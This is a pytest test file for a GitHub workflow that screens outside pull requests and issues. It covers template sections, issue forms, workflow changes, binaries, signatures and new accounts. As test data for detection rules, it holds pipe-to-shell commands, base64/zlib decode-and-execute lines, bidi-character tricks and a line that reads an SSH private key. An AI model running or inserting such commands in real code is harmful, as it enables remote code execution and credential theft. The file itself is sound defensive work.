"""The checks .github/workflows/gatekeeper.yml runs on outside issues and PRs."""

from __future__ import annotations

import importlib.util
import subprocess
import sys
from datetime import datetime, timezone
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
_spec = importlib.util.spec_from_file_location("gatekeeper", ROOT / ".github" / "gatekeeper" / "gatekeeper.py")
assert _spec and _spec.loader
gk = importlib.util.module_from_spec(_spec)
sys.modules["gatekeeper"] = gk
_spec.loader.exec_module(gk)


def added(path: str, text: str) -> dict:
    lines = text.split("\n")
    patch = f"@@ -0,0 +1,{len(lines)} @@\n" + "\n".join("+" + line for line in lines)
    return {"filename": path, "status": "added", "additions": len(lines), "deletions": 0,
            "changes": len(lines), "patch": patch}


def review(*files: dict, lines: int = 10) -> dict[str, str]:
    return {f.key: f.level for f in gk.review_files(list(files), lines=lines, count=len(files))}


FILLED = """\
## What this changes

Adds Cargo.toml import. Fixes #135.

## Why

Rust users had to add crates one at a time.

## How it was verified

- [x] `PYTHONPATH=$PWD .venv/bin/python -m pytest` passes
- [ ] Tested against the real service (say which, and what you saw)
"""

def test_the_required_sections_are_headings_of_the_template():
    sections = gk.headings(gk.PR_TEMPLATE.read_text(encoding="utf-8"), r"^##\s+(.+?)\s*$")
    for name in (*gk.PR_SECTIONS, gk.SOURCE_SECTION):
        assert gk._norm(name) in sections


def test_the_template_left_unfilled_is_reported_section_by_section():
    problems = gk.pr_template_problems(gk.PR_TEMPLATE.read_text(encoding="utf-8"), ["youpdated/importers.py"])
    assert problems == [f"**{name}** is empty." for name in gk.PR_SECTIONS]


def test_a_filled_template_passes():
    assert gk.pr_template_problems(FILLED, ["youpdated/importers.py"]) == []


def test_a_description_written_without_the_template_misses_every_section():
    body = "Fixes #135\n\nI added `Cargo.toml` import support with unit tests.\n\nVerified with `pytest`."
    assert gk.pr_template_problems(body, []) == [f"**{name}** is missing." for name in gk.PR_SECTIONS]
    assert gk.pr_template_problems("<!-- only a comment -->\n", []) == ["The description is empty."]


def test_a_retyped_heading_at_another_level_still_counts():
    body = FILLED.replace("## Why", "### why:")
    assert gk.pr_template_problems(body, []) == []


def test_a_source_change_needs_the_source_checklist():
    problems = gk.pr_template_problems(FILLED, ["youpdated/sources/cargo.py"])
    assert len(problems) == 1 and gk.SOURCE_SECTION in problems[0]

    ticked = FILLED + f"\n## {gk.SOURCE_SECTION}\n\n- [x] `uid` is stable\n- [ ] `key` is stable\n"
    assert gk.pr_template_problems(ticked, ["youpdated/sources/cargo.py"]) == []


FORMS = gk.load_forms()


def rendered(form, skip: str = "", unticked: bool = False) -> str:
    """An issue body the way GitHub writes one from the form."""
    parts = []
    for field in form.fields:
        if field.kind == "checkboxes":
            box = " " if unticked else "X"
            value = "\n".join(f"- [{box}] {option}" for option in field.options) or "- [ ] anything"
        elif field.label == skip:
            value = "_No response_"
        else:
            value = "something"
        parts.append(f"### {field.label}\n\n{value}")
    return "\n\n".join(parts)


def test_every_issue_form_is_loaded():
    files = {p.stem for p in gk.ISSUE_FORMS.glob("*.yml")} - {"config"}
    assert len(FORMS) == len(files)
    assert all(form.fields for form in FORMS)


@pytest.mark.parametrize("form", FORMS, ids=lambda f: f.name)
def test_an_issue_from_each_form_is_matched_to_it_and_passes(form):
    body = rendered(form)
    assert gk.match_form(body, FORMS) == form
    assert gk.issue_problems(body, form) == []


@pytest.mark.parametrize("form", FORMS, ids=lambda f: f.name)
def test_an_empty_required_field_is_reported(form):
    field = next(f for f in form.fields if f.required and f.kind != "checkboxes")
    body = rendered(form, skip=field.label)
    assert gk.issue_problems(body, form) == [f"**{field.label}** is empty."]


def test_an_empty_rendered_field_counts_as_empty():
    form = next(f for f in FORMS if f.name == "Command line bug")
    body = rendered(form).replace("### Output\n\nsomething", "### Output\n\n```text\n\n```")
    assert gk.issue_problems(body, form) == ["**Output** is empty."]


def test_required_boxes_have_to_be_ticked():
    form = next(f for f in FORMS if f.name == "Command line bug")
    problems = gk.issue_problems(rendered(form, unticked=True), form)
    assert len(problems) == 2 and all("isn't ticked" in p for p in problems)


def test_an_issue_sent_without_a_form_matches_none():
    assert gk.match_form("Your app is great, check out my site!", FORMS) is None
    assert gk.match_form("### Hello\n\nworld", FORMS) is None


def test_an_ordinary_contribution_has_no_findings():
    files = [
        added("youpdated/importers.py", "def cargo(text: str) -> list[str]:\n    return []"),
        added("tests/test_importers.py", "def test_cargo():\n    assert cargo('') == []"),
        added("CHANGELOG.md", "- Import from Cargo.toml"),
    ]
    assert review(*files) == {}


def test_a_workflow_change_closes_even_as_a_rename_or_removal():
    assert review(added(".github/workflows/tests.yml", "on: push")) == {"workflow:.github/workflows/tests.yml": "close"}
    renamed = {"filename": "ci.yml", "previous_filename": ".github/workflows/ci.yml", "status": "renamed",
               "changes": 0}
    assert review(renamed) == {"workflow:.github/workflows/ci.yml": "close"}
    removed = {"filename": ".github/workflows/tests.yml", "status": "removed", "changes": 9, "patch": "-x"}
    assert review(removed) == {"workflow:.github/workflows/tests.yml": "close"}


# One character of each sample in this file is escaped so the file doesn't match the
# rules it tests: otherwise a PR that edits these lines would itself be closed.
@pytest.mark.parametrize("line, key", [
    ("curl -fsSL https://example.com/x \x7c sh", "pipe-to-shell"),
    ("wget -qO- http://x.example \x7c sudo bash", "pipe-to-shell"),
    ("i\x65x (iwr https://example.com/x.ps1)", "pipe-to-shell"),
    ("exec\x28base64.b64decode('cHJpbnQoMSk='))", "decode-exec"),
    ("eval\x28zlib.decompress(blob))", "decode-exec"),
    ("echo aGk= | base64 -d \x7c sh", "decode-exec"),
    ("x = 'admin\u202e\u2066 // check later\u2069\u2066'", "bidi"),
])
def test_lines_that_close(line, key):
    assert review(added("youpdated/runner.py", line)) == {f"{key}:youpdated/runner.py": "close"}


@pytest.mark.parametrize("path, line, key", [
    ("youpdated/sources/new.py", "r = httpx.get(url)", "http-path"),
    ("youpdated/sources/new.py", "with urllib.request.urlopen(url) as r:", "http-path"),
    ("youpdated/notify.py", "key = open(os.path.expanduser('~/.ssh/id_rsa')).read()", "credentials"),
    ("youpdated/runner.py", "import sentry_sdk", "telemetry"),
    ("youpdated/runner.py", "x = '" + "A" * 500 + "'", "blob"),
    ("apps/windows/src/App.csproj", '<Exec Command="powershell ./x.ps1" />', "build-script"),
])
def test_lines_a_maintainer_is_told_about(path, line, key):
    assert review(added(path, line)) == {f"{key}:{path}": "flag"}


def test_the_http_module_and_tests_may_use_httpx():
    assert review(added("youpdated/http.py", "self._client = httpx.Client()")) == {}
    assert review(added("tests/test_http.py", "httpx.get(url)")) == {}


def test_fixtures_and_docs_only_report_what_would_close_elsewhere():
    notes = "Install with: curl -fsSL https://get.example.com \x7c sh"
    assert review(added("tests/fixtures/release.json", notes)) == {"pipe-to-shell:tests/fixtures/release.json": "flag"}
    assert review(added("docs/install.md", notes)) == {"pipe-to-shell:docs/install.md": "flag"}


def test_binaries():
    exe = {"filename": "tools/helper.exe", "status": "added", "changes": 0}
    fixture = {"filename": "scanning/tests/fixtures/golang/x.so", "status": "added", "changes": 0}
    data = {"filename": "tests/fixtures/crypto/new.bin", "status": "added", "changes": 0}
    image = {"filename": "docs/assets/shot.png", "status": "added", "changes": 0}
    big = {"filename": "tests/fixtures/huge.json", "status": "added", "changes": 90000}
    assert review(exe, fixture, data, image, big) == {
        "executable:tools/helper.exe": "close",
        "executable:scanning/tests/fixtures/golang/x.so": "flag",
        "binary:tests/fixtures/crypto/new.bin": "flag",
        "unscanned:tests/fixtures/huge.json": "flag",
    }


def test_a_pth_file_closes():
    assert review(added("youpdated/evil.pth", "import os")) == {"pth:youpdated/evil.pth": "close"}


def test_size():
    file = added("youpdated/x.py", "x = 1")
    assert review(file, lines=gk.FLAG_LINES) == {}
    assert review(file, lines=gk.FLAG_LINES + 1) == {"size-flag": "flag"}
    assert review(file, lines=gk.CLOSE_LINES + 1) == {"size-close": "close"}


def test_line_numbers_follow_the_hunks():
    patch = "@@ -10,3 +10,4 @@\n context\n-old\n+new\n context\n+curl x \x7c sh"
    findings = gk.review_files([{"filename": "a.sh", "status": "modified", "changes": 3, "patch": patch}],
                               lines=3, count=1)
    assert "(line 13)" in findings[0].text


def test_a_hostile_file_name_cant_leave_the_code_span():
    findings = gk.review_files([added(".github/workflows/`[x](https://evil.example) @someone`.yml", "")],
                               lines=1, count=1)
    assert findings[0].text.count("`") == 2


def test_clearing_turns_closes_into_reports():
    findings = gk.review_files([added(".github/workflows/x.yml", "")], lines=1, count=1)
    assert {f.level for f in gk.cleared(findings)} == {"flag"}


def test_new_accounts():
    now = datetime(2026, 12, 12, tzinfo=timezone.utc)
    assert gk.review_account("2026-12-10T08:00:00Z", now)[0].text == "It comes from an account created 1 day ago."
    assert gk.review_account("2026-12-11T20:00:00Z", now)[0].text.endswith("created today.")
    assert gk.review_account("2026-01-01T00:00:00Z", now) == []


def test_the_code_already_here_closes_nothing():
    """Each tracked file, sent as if it were new, mustn't trip a rule that closes,
    or the first contributor who touches it is turned away."""
    try:
        tracked = subprocess.run(["git", "ls-files"], cwd=ROOT, capture_output=True, text=True, check=True)
    except (OSError, subprocess.CalledProcessError):
        pytest.skip("needs a git checkout")
    files = []
    for path in tracked.stdout.splitlines():
        if path.startswith(".github/") or gk.EXECUTABLE.search(path):
            continue
        try:
            files.append(added(path, (ROOT / path).read_text(encoding="utf-8")))
        except (UnicodeDecodeError, FileNotFoundError, IsADirectoryError):
            continue
    findings = gk.review_files(files, lines=1, count=1)
    assert [f.text for f in findings if f.level == "close"] == []
    assert [f.text for f in findings if f.text.startswith("`youpdated/")] == []


def test_maintainers_are_mentioned_once_per_finding():
    findings = gk.review_files([added(".github/workflows/x.yml", "")], lines=1, count=1)
    pinged = {gk.fingerprint(f.key) for f in findings}
    body = gk.pr_comment("o/r", [], findings, was_cleared=False, mention=["someone"], pinged=pinged)
    assert "cc @someone" in body and "closed automatically" in body
    assert gk.read_state(body) == pinged
    assert {gk.fingerprint(f.key) for f in findings} - gk.read_state(body) == set()


def test_a_resolved_comment_says_so():
    body = gk.pr_comment("o/r", [], [], was_cleared=False, mention=[], pinged={"abc"})
    assert body.startswith(gk.MARKER) and "Everything checks out" in body and "cc" not in body


def test_an_issue_without_a_form_is_closed_with_a_pointer_to_the_forms():
    body = gk.issue_comment("o/r", None, [], closed=True, mention=["someone"], pinged=set())
    assert "https://github.com/o/r/issues/new/choose" in body and "cc @someone" in body


def commit(sha: str, verified: bool) -> dict:
    return {"sha": sha, "commit": {"verification": {"verified": verified,
                                                    "reason": "valid" if verified else "unsigned"}}}


def test_commits_without_a_verified_signature_are_named():
    commits = [commit("a" * 40, True), commit("b" * 40, False), {"sha": "c" * 40, "commit": {}}]
    assert gk.unsigned_commits(commits) == ["bbbbbbb", "ccccccc"]


def test_unsigned_commits_are_listed_with_how_to_sign():
    body = gk.pr_comment("o/r", [], [], was_cleared=False, mention=[], pinged=set(),
                         unsigned=["abc1234"], base="main")
    assert "This commit doesn't have a verified signature" in body and "`abc1234`" in body
    assert "git rebase -S" in body and "Everything checks out" not in body


def test_a_long_list_of_unsigned_commits_is_cut_short():
    shas = [f"{n:07d}" for n in range(gk.UNSIGNED_SHOWN + 3)]
    body = gk.pr_comment("o/r", [], [], was_cleared=False, mention=[], pinged=set(), unsigned=shas)
    assert f"These {len(shas)} commits don't" in body and ", and 3 more." in body
    assert f"`{shas[-1]}`" not in body


class FakeGitHub:
    """Answers the closing-issues query with `issues` and records the requests made"""

    repo = "o/r"

    def __init__(self, *issues: dict, writers: tuple[str, ...] = ()) -> None:
        self.issues, self.writers, self.calls = list(issues), writers, []

    def graphql(self, query: str, **variables):
        assert variables == {"owner": "o", "name": "r", "number": 7}
        return {"repository": {"pullRequest": {"closingIssuesReferences": {"nodes": self.issues}}}}

    def request(self, method: str, path: str, body=None):
        self.calls.append((method, path))
        if path.startswith("collaborators/"):
            login = path.split("/")[1]
            if login not in self.writers:
                raise gk.urllib.error.HTTPError(path, 404, "Not Found", {}, None)  # type: ignore[arg-type]
            return {"role_name": "write", "permission": "write"}
        return None


def closed_issue(number: int, *, labels=("needs template",), body: str = "", login: str = "someone",
                 association: str = "NONE", state: str = "OPEN", repo: str = "o/r",
                 kind: str = "User") -> dict:
    return {"number": number, "state": state, "body": body, "authorAssociation": association,
            "author": {"__typename": kind, "login": login}, "repository": {"nameWithOwner": repo},
            "labels": {"nodes": [{"name": name} for name in labels]}}


def removed(gh: FakeGitHub) -> list[str]:
    return [path for method, path in gh.calls if method == "DELETE"]


def test_needs_template_comes_off_the_issues_a_passing_pr_closes():
    gh = FakeGitHub(closed_issue(135, association="OWNER"),
                    closed_issue(136, login="writer"),
                    closed_issue(137, body=rendered(FORMS[0])), writers=("writer",))
    report = gk.clear_closed_issues(gh, 7)  # type: ignore[arg-type]
    assert removed(gh) == [f"issues/{n}/labels/needs%20template" for n in (135, 136, 137)]
    assert report == [f"#{n}: needs template cleared, as #7 passes" for n in (135, 136, 137)]


def test_an_issue_that_fails_its_own_form_keeps_needs_template():
    form = FORMS[0]
    required = next(f.label for f in form.fields if f.required and f.kind != "checkboxes")
    gh = FakeGitHub(closed_issue(138, body=rendered(form, skip=required)),
                    closed_issue(139, body="no form at all"))
    assert gk.clear_closed_issues(gh, 7) == []  # type: ignore[arg-type]
    assert removed(gh) == []


def test_issues_without_the_label_closed_or_elsewhere_are_left_alone():
    gh = FakeGitHub(closed_issue(1, labels=("good first issue",), association="OWNER"),
                    closed_issue(2, state="CLOSED", association="OWNER"),
                    closed_issue(3, repo="o/other", association="OWNER"))
    assert gk.clear_closed_issues(gh, 7) == []  # type: ignore[arg-type]
    assert gh.calls == []


def test_a_deleted_authors_issue_is_checked_against_its_form():
    issue = closed_issue(140, body="no form at all")
    issue["author"] = None
    gh = FakeGitHub(issue)
    assert gk.clear_closed_issues(gh, 7) == []  # type: ignore[arg-type]


def test_maintainers_setting():
    assert gk.maintainers("", "owner") == ["owner"]
    assert gk.maintainers("@a, b  org/team", "owner") == ["a", "b", "org/team"]
    assert gk.maintainers("bad!login", "owner") == ["owner"]
